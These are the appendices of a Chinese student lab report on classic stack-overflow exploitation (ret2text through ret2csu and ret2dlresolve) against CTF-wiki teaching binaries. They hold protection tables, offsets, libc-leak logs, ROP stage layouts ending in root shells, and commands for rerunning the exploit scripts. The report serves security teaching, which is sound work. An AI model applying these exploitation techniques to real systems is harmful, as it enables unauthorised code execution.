本实验的所有操作都在本机隔离容器内进行，靶场是 CTF-wiki 公开的教学二进制，没有对任何真实主机、网络服务或他人系统发起攻击。报告中的 shellcode、ROP 链和 ret2dlresolve 代码仅用于课程实验与防御研究；读者不应将其用于未授权的系统。实验 2B 的堆利用、远程利用、PIE/Canary 绕过等内容不在本报告范围内。

# 附录 A　哈希与保护矩阵

## A.1 靶场哈希

完整清单见 `evidence/hashes.txt`。下表是报告生成时的关键文件（SHA-256 前 16 位）：

| 文件 | SHA-256（前 16 位） |
| --- | --- |
| `targets/ret2text` | `edf54bc12bb24c98` |
| `targets/ret2shellcode` | `ef0b9645c0c5609d` |
| `targets/ret2shellcode_rwx` | `2815c4e76c071578` |
| `targets/ret2syscall` | `d0886c2165237b99` |
| `targets/ret2libc1` | `c5603c89e49279a6` |
| `targets/ret2libc2` | `dbad0d8698945060` |
| `targets/ret2libc3` | `f3683777aae2eb28` |
| `targets/level5` | `16c4c3a872b2cf50` |
| `targets/main_partial_relro_32` | 见 `evidence/hashes.txt` |

## A.2 checksec 摘要

```text
ret2text        i386  NX on   No PIE  Partial RELRO  No canary
ret2shellcode   i386  NX off  No PIE  Partial RELRO  No canary  (原始数据段 RW)
ret2shellcode_rwx i386 NX off No PIE  Partial RELRO  No canary  (数据段 RWE)
ret2syscall     i386  NX on   No PIE  Partial RELRO  No canary  (static)
ret2libc1       i386  NX on   No PIE  Partial RELRO  No canary
ret2libc2       i386  NX on   No PIE  Partial RELRO  No canary
ret2libc3       i386  NX on   No PIE  Partial RELRO  No canary
level5          amd64 NX on   No PIE  Partial RELRO  No canary
main_partial_relro_32 i386 NX on No PIE Partial RELRO No canary
```

## A.3 自动验证汇总

`evidence/verify.json` 的关键字段：

```json
{
  "all_passed": true,
  "cases": [
    {"name": "ret2text", "returncode": 0, "passed": true},
    {"name": "ret2shellcode", "returncode": 0, "passed": true},
    {"name": "ret2syscall", "returncode": 0, "passed": true},
    {"name": "ret2libc1", "returncode": 0, "passed": true},
    {"name": "ret2libc2", "returncode": 0, "passed": true},
    {"name": "ret2libc3", "returncode": 0, "passed": true},
    {"name": "ret2csu", "returncode": 0, "passed": true},
    {"name": "ret2dlresolve", "returncode": 0, "passed": true}
  ]
}
```

# 附录 B　关键日志

## B.1 ret2text 的偏移（qemu gdbstub）

```text
Breakpoint 1, 0x080486ae in main () at ret2text.c:24
ebp            0xffffed68          0xffffed68
eax            0xffffecfc          -4868
esp            0xffffece0          0xffffece0
0xffffece0: 0xffffecfc 0x00000000 0x00000001 0x00000000
```

`ebp - eax = 0x6c`，返回地址偏移 `0x70 = 112`。

## B.2 ret2libc3 的泄露与映射

```text
[*] puts@plt = 0x8048460, _start = 0x80484d0, __libc_start_main@got = 0x804a024
[*] leaked __libc_start_main = 0x40852de0
[*] libc base = 0x40838000
[*] maps: 40838000-40851000 r--p ... /usr/lib/i386-linux-gnu/libc-2.31.so
[*] libc base = 0x40838000, system = 0x40879780, /bin/sh = 0x409c6363
uid=0(root) gid=0(root) groups=0(root)
PWNED_ret2libc3
```

## B.3 ret2csu 的三阶段

```text
[*] write@got = 0x601018, read@got = 0x601020, bss = 0x601040
[*] csu front = 0x400600, csu end = 0x40061a
[*] 阶段 1：write(1, write@got, 8) 泄露 libc
[*] leaked write = 0x7fffff6e6280
[*] libc base = 0x7fffff5d8000, execve = 0x7fffff6bb170
[*] 阶段 2：read(0, bss, 16) 写入 execve 地址与 /bin/sh
[*] 阶段 3：execve(bss+8, NULL, NULL)
uid=0(root) gid=0(root) groups=0(root)
PWNED_ret2csu
```

## B.4 ret2dlresolve 的布局

```text
[*] bss = 0x804c028, base = 0x804c828
[*] VERSYM[0x464] = 0 -> version=NULL
[*] fake reloc @ 0x804c838, fake sym @ 0x804c84c, "system" @ 0x804c85c
[*] reloc_index = 0x44d4, r_info = 0x46407, st_name = 0x45b0
[*] stage1 = 144 bytes, stage2 = 136 bytes
uid=0(root) gid=0(root) groups=0(root)
PWNED_ret2dlresolve
```

# 附录 C　目录与复现

## C.1 源码目录

```text
宋禹彤_202628015059017_ex2A_src/
├── docker/{Dockerfile,run.sh,requirements.txt}
├── targets/{靶场二进制, 源码, Makefile, README.md, fetch_targets.sh}
├── basic/{ret2text,ret2shellcode,ret2syscall,ret2libc1,ret2libc2,ret2libc3}/exploit.py
├── medium/ret2csu/exploit.py
├── advanced/ret2dlresolve/exploit.py
├── tools/{gdb_qemu.sh,patch_rwx.py,checksec_all.sh,collect_evidence.sh,run_all.py}
├── evidence/{checksec,disasm,gdb,runs,hashes.txt,verify.json}
└── report/{report.md,report.css,build_report.py,figures/}
```

## C.2 常用命令

```bash
# 进入环境
./docker/run.sh

# 单题交互式
cd basic/ret2text && python3 exploit.py

# 单题自动验证
cd basic/ret2text && AUTO=1 python3 exploit.py

# 全部验证
python3 tools/run_all.py

# 采集证据
./tools/collect_evidence.sh

# gdb（qemu gdbstub）
tools/gdb_qemu.sh targets/ret2text 0x80486ae
tools/gdb_qemu.sh targets/level5 0x40057f
```

## C.3 报告构建

报告源文件是 `report/report.md`，插图由 `report/figures/make_figures.py` 生成，构建脚本是 `report/build_report.py`：

```bash
cd report
python3 -m venv .venv-report
. .venv-report/bin/activate
pip install weasyprint python-docx pyyaml
python3 figures/make_figures.py
python3 build_report.py
```

在 macOS 上，WeasyPrint 需要把 Homebrew 的库路径加入 `DYLD_FALLBACK_LIBRARY_PATH`，构建脚本会自动设置。PDF 与 DOCX 输出到 `EX2A` 目录，文件名严格按课程要求。

# 附录 D　参考资料

1. 《软件与系统安全》实验 2 讲解，2026，课件第 4–75 页、第 115 页。
2. CTF-wiki，基本 ROP：https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/basic-rop/
3. CTF-wiki，中级 ROP：https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/medium-rop/
4. CTF-wiki，高级 ROP / ret2dlresolve：https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/advanced-rop/ret2dlresolve/
5. CTF-wiki，ctf-challenges 靶场仓库：https://github.com/ctf-wiki/ctf-challenges
6. Randal E. Bryant, David R. O'Hallaron. *Computer Systems: A Programmer's Perspective*, 3rd ed. 第 3 章（栈帧、调用约定）、第 7 章（链接、PLT/GOT）、第 9 章（虚拟内存）。
7. pwntools 文档：https://docs.pwntools.com/
8. ROPgadget：https://github.com/JonathanSalwan/ROPgadget
9. libc-database：https://github.com/niklasb/libc-database
10. Nightmare ROP：https://guyinatuxedo.github.io/rop.html
11. ired.team，ret2libc：https://www.ired.team/offensive-security/code-injection-process-injection/binary-exploitation/return-to-libc-ret2libc

# 附录 E　提交说明

最终提交的 ZIP 结构：

```text
宋禹彤_202628015059017_EX2A/
├── 宋禹彤_202628015059017_ex2A_src/        # 源码 + Git 历史 + 证据 + 报告源文件
├── 宋禹彤_202628015059017_ex2A_report.pdf
├── 宋禹彤_202628015059017_ex2A_report.docx
└── 宋禹彤_202628015059017_ex2A_play.mp4    # 用户录制后放入
```

课程要求不要压缩为 rar/7zip，不要加密；`package.sh` 会检查四个文件是否存在、排除缓存、用 `zip -r -X` 打包并打印 SHA-256。视频录制步骤见同目录的《实验2A-视频录制指南.md》。
